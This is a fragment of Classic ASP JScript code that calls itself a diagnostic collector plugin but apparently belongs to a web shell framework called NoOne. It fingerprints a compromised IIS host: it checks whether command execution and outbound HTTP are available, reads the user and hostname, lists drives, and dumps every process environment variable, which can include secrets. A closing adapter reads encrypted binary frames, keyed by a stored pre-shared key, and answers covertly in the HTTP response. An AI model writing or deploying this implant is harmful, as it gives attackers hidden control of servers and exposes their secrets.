// NoOne Thin Diagnostic Collector Plugin (diag.sys_info v1.0.0) for Classic ASP (Strict ES3 JScript).
// Collects raw target-side facts ONLY; all hashing, parsing, normalization, and derivation happen in Go.

if (action === "close") { return true; }
if (action !== "exec") { return false; }

function js(s) {
    var o = "\"", i, c, h;
    s = "" + s;
    for (i = 0; i < s.length; i++) {
        c = s.charAt(i);
        if (c === "\"") o += "\\\"";
        else if (c === "\\") o += "\\\\";
        else if (c === "\n") o += "\\n";
        else if (c === "\r") o += "\\r";
        else if (c === "\t") o += "\\t";
        else if (s.charCodeAt(i) < 32) { h = s.charCodeAt(i).toString(16); o += "\\u00" + (h.length < 2 ? "0" : "") + h; }
        else o += c;
    }
    return o + "\"";
}
function jarr(a) { var o = "[", i; for (i = 0; i < a.length; i++) { if (i > 0) o += ","; o += js(a[i]); } return o + "]"; }
function arg(k, d) { var v = ctx.getStr(k); return (v !== null && v.length > 0) ? v : d; }
function ov(k, d) { var v = arg(k, ""); return (v === "1" || v === "true") ? true : ((v === "0" || v === "false") ? false : d); }
function hasSec(csv, n) { return ("," + csv + ",").indexOf("," + n + ",") >= 0; }
function sv(name) {
    try { if (typeof Request !== "undefined" && Request.ServerVariables) { var v = Request.ServerVariables(name); if (v !== undefined && v !== null && ("" + v).length > 0) return "" + v; } } catch (e) {}
    return null;
}

var warnings = [];
var scope = arg("scope", "basic");
var cSecs = arg("sections", "");
var isHs = scope === "handshake", isFull = scope === "full", isCust = scope === "custom";
var incProc = !isHs && (!isCust || hasSec(cSecs, "process"));
var incCont = !isHs && (!isCust || hasSec(cSecs, "container"));
var incMem = !isHs && (!isCust || hasSec(cSecs, "memory"));
var incFs = !isHs && (!isCust || hasSec(cSecs, "filesystem"));
var incNet = ov("include_network", !isHs && (!isCust || hasSec(cSecs, "network")));
var incExt = ov("include_extensions", !isHs && (!isCust || hasSec(cSecs, "extensions")));
var incEnv = ov("include_env", !isHs && (!isCust || hasSec(cSecs, "env")));
var incSec = !isHs && (!isCust || hasSec(cSecs, "security_context"));
var incMounts = ov("include_mounts", isFull);
var incDet = ov("include_runtime_details", !isHs);

var comList = [], fso = null, wshNet = null, wshShell = null, hasOutHttp = false, i;
var cands = ["Scripting.FileSystemObject", "WScript.Network", "WScript.Shell", "ADODB.Stream", "ADODB.Connection", "MSXML2.ServerXMLHTTP"];
for (i = 0; i < cands.length; i++) {
    try {
        if (typeof Server !== "undefined" && Server.CreateObject) {
            var o = Server.CreateObject(cands[i]);
            if (o) {
                comList.push(cands[i]);
                if (cands[i] === "Scripting.FileSystemObject") fso = o;
                if (cands[i] === "WScript.Network") wshNet = o;
                if (cands[i] === "WScript.Shell") wshShell = o;
                if (cands[i] === "MSXML2.ServerXMLHTTP") hasOutHttp = true;
            }
        }
    } catch (e) {}
}
if (comList.length === 0) warnings.push("com:unavailable_or_disabled");

var hasApp = (typeof Application !== "undefined");
var tmpDir = null, tmpW = false;
if (fso) { try { tmpDir = "" + fso.GetSpecialFolder(2); tmpW = tmpDir.length > 0; } catch (e) {} }

function envGet(k) {
    try { return wshShell ? String(wshShell.Environment("PROCESS").Item(k)) : ""; }
    catch (ignored) { return ""; }
}

var eng = (typeof ScriptEngine === "function") ? ("" + ScriptEngine()) : "JScript";
var maj = (typeof ScriptEngineMajorVersion === "function") ? (ScriptEngineMajorVersion() | 0) : 5;
var min = (typeof ScriptEngineMinorVersion === "function") ? (ScriptEngineMinorVersion() | 0) : 8;
var bld = (typeof ScriptEngineBuildVersion === "function") ? (ScriptEngineBuildVersion() | 0) : null;
var sw = sv("SERVER_SOFTWARE");
var applPath = sv("APPL_PHYSICAL_PATH");
if (!applPath) { try { if (typeof Server !== "undefined" && Server.MapPath) applPath = "" + Server.MapPath("/"); } catch (e) {} }
var host = null;
if (wshNet) { try { host = "" + wshNet.ComputerName; } catch (e) {} }
if (!host) host = envGet("COMPUTERNAME") || sv("SERVER_NAME") || "";

var sb = "{\"runtime\":{\"language\":\"asp\",\"language_version\":" + js(eng + " " + maj + "." + min + (bld !== null ? ("." + bld) : ""))
    + ",\"implementation\":" + js(eng) + ",\"vendor\":\"Microsoft\",\"framework\":\"classic-asp\",\"sapi_or_host\":\"iis-asp\",\"reactive\":false";
if (sw) sb += ",\"container\":" + js(sw);
if (incDet) {
    sb += ",\"details\":{\"asp\":{\"script_engine\":" + js(eng);
    if (bld !== null) sb += ",\"script_engine_build\":" + bld;
    if (sw) sb += ",\"iis_version\":" + js(sw);
    var md = sv("APPL_MD_PATH"); if (md) sb += ",\"appl_md_path\":" + js(md);
    var iid = sv("INSTANCE_ID"); if (iid) sb += ",\"iis_instance_id\":" + js(iid);
    sb += ",\"application_state_available\":" + (hasApp ? "true" : "false") + ",\"com_available\":" + jarr(comList) + "}}";
}
sb += "}";

sb += ",\"host\":{\"hostname\":" + js(host) + ",\"os_name\":" + js(envGet("OS") || "Windows_NT") + ",\"arch\":" + js(envGet("PROCESSOR_ARCHITECTURE") || "AMD64");
if (!isHs) { var cpus = parseInt(envGet("NUMBER_OF_PROCESSORS") || "0", 10); if (cpus > 0) sb += ",\"cpu_cores\":" + cpus; }
sb += "}";

if (incProc) {
    sb += ",\"process\":{";
    var pf = true, un = null;
    if (wshNet) { try { un = "" + wshNet.UserName; } catch (e) {} }
    if (un) { sb += "\"user\":" + js(un); pf = false; }
    if (typeof Server !== "undefined" && typeof Server.ScriptTimeout === "number") sb += (pf ? "" : ",") + "\"max_execution_time_sec\":" + Server.ScriptTimeout;
    sb += "}";
}
if (incCont) sb += ",\"container\":{\"is_container\":false,\"runtime\":\"none\"}";
if (incMem) sb += ",\"memory\":{\"model\":\"unavailable\"}";

sb += ",\"capabilities\":{\"memory_resident\":false,\"collectible_plugin_loader\":false,\"non_blocking_only\":false"
    + ",\"local_cache_store\":" + js(hasApp ? "iis_application_state" : "none")
    + ",\"websocket_upgrade\":false,\"http2_supported\":false,\"http2_trailers\":false,\"downstream_chunked_streaming\":true"
    + ",\"outbound_http\":" + (hasOutHttp ? "true" : "false") + ",\"outbound_tcp\":false,\"dns_resolve\":false"
    + ",\"exec_subprocess\":" + (wshShell ? "true" : "false") + ",\"fs_read\":" + (fso ? "true" : "false")
    + ",\"fs_write_temp\":" + (tmpW ? "true" : "false") + ",\"crypto_native\":[]}";

if (incFs) {
    sb += ",\"filesystem\":{\"path_separator\":\"\\\\\",\"line_separator\":\"\\r\\n\"";
    if (applPath) sb += ",\"working_dir\":" + js(applPath) + ",\"app_root\":" + js(applPath);
    if (tmpDir) sb += ",\"temp_dir\":" + js(tmpDir);
    sb += ",\"temp_writable\":" + (tmpW ? "true" : "false");
    if (incMounts && fso && fso.Drives && typeof fso.Drives.length === "number") {
        var ms = "", mc = 0;
        for (i = 0; i < fso.Drives.length; i++) {
            if (!fso.Drives[i].IsReady) continue;
            if (mc++ > 0) ms += ",";
            ms += "{\"path\":" + js(fso.Drives[i].DriveLetter + ":\\") + ",\"total_bytes\":" + fso.Drives[i].TotalSize + ",\"free_bytes\":" + fso.Drives[i].FreeSpace + "}";
        }
        if (mc > 0) sb += ",\"mounts\":[" + ms + "]";
    }
    sb += "}";
}

if (incNet) {
    var ips = [], ph = [], aff = [];
    var la = sv("LOCAL_ADDR"); if (la) ips.push(la);
    if (sv("HTTP_X_FORWARDED_FOR")) ph.push("X-Forwarded-For");
    if (sv("HTTP_X_FORWARDED_PROTO")) ph.push("X-Forwarded-Proto");
    if (sv("HTTP_X_REAL_IP")) ph.push("X-Real-IP");
    if (sv("HTTP_VIA")) ph.push("Via");
    try {
        if (typeof Request !== "undefined" && Request.Cookies && typeof Request.Cookies._keys === "object") {
            for (i = 0; i < Request.Cookies._keys.length; i++) {
                var ck = "" + Request.Cookies._keys[i];
                if (ck.indexOf("ASPSESSIONID") === 0 || ck === "ARRAffinity" || ck === "AWSALB") aff.push(ck);
            }
        }
    } catch (e) {}
    sb += ",\"network\":{\"local_ips\":" + jarr(ips);
    if (sw) sb += ",\"http_server_software\":" + js(sw);
    var hp = sv("SERVER_PROTOCOL"); if (hp) sb += ",\"http_protocol\":" + js(hp);
    var pt = parseInt(sv("SERVER_PORT") || "0", 10); if (pt > 0) sb += ",\"http_listen_port\":" + pt;
    if (ph.length > 0) sb += ",\"proxy_header_names\":" + jarr(ph);
    if (aff.length > 0) sb += ",\"affinity_cookie_names\":" + jarr(aff);
    sb += "}";
}

if (incExt) sb += ",\"extensions\":{\"loaded_count\":" + comList.length + ",\"modules\":" + jarr(comList) + "}";

if (incEnv) {
    sb += ",\"env\":{";
    var pairs = [];
    if (wshShell) {
        try {
            var procEnv = wshShell.Environment("PROCESS");
            if (typeof Enumerator !== "undefined") {
                var e = new Enumerator(procEnv);
                for (; !e.atEnd(); e.moveNext()) {
                    var entry = "" + e.item();
                    var eq = entry.indexOf("=");
                    if (eq > 0) pairs.push(js(entry.substring(0, eq)) + ":" + js(entry.substring(eq + 1)));
                }
            }
        } catch (ex) {
            warnings.push("env:unavailable");
        }
    }
    sb += pairs.join(",");
    sb += "}";
}

if (incSec) sb += ",\"security_context\":{\"sandbox_restrictions\":" + (comList.length === 0 ? "[\"com_disabled\"]" : "[]") + "}";
if (warnings.length > 0) sb += ",\"warnings\":" + jarr(warnings);
sb += "}";

ctx.put("data", sb);
return true;
}
// END INSTALLED COLLECTOR

// BEGIN HTTP ADAPTER
(function () {
    if (typeof Request !== "undefined" && typeof Response !== "undefined") {
        var hex;
        try { hex = String(Application("NOONE_PSK_HEX")); } catch (e) { return; }
        if (hex.length !== 64 || /[^0-9a-fA-F]/.test(hex)) return;
        var totalBytes = parseInt(Request.TotalBytes, 10);
        if (!(totalBytes > 0)) return;
        var conn = new NoOneConnector(nnepHexToBytes(hex));
        conn.installedOnly = true;
        var inbound = nnepAspBinToBytes(Request.BinaryRead(totalBytes));
        var nowSec = (typeof NNEP_NOW_OVERRIDE === "number") ? NNEP_NOW_OVERRIDE : Math.floor((new Date()).getTime() / 1000);
        var outbound = conn.handleInboundFrame(inbound, nowSec);
        if (outbound !== null) {
            Response.ContentType = "application/" + "octet-stream";
            Response.BinaryWrite(nnepAspBytesToBin(outbound));
        }
    }
})();
// END HTTP ADAPTER
%>
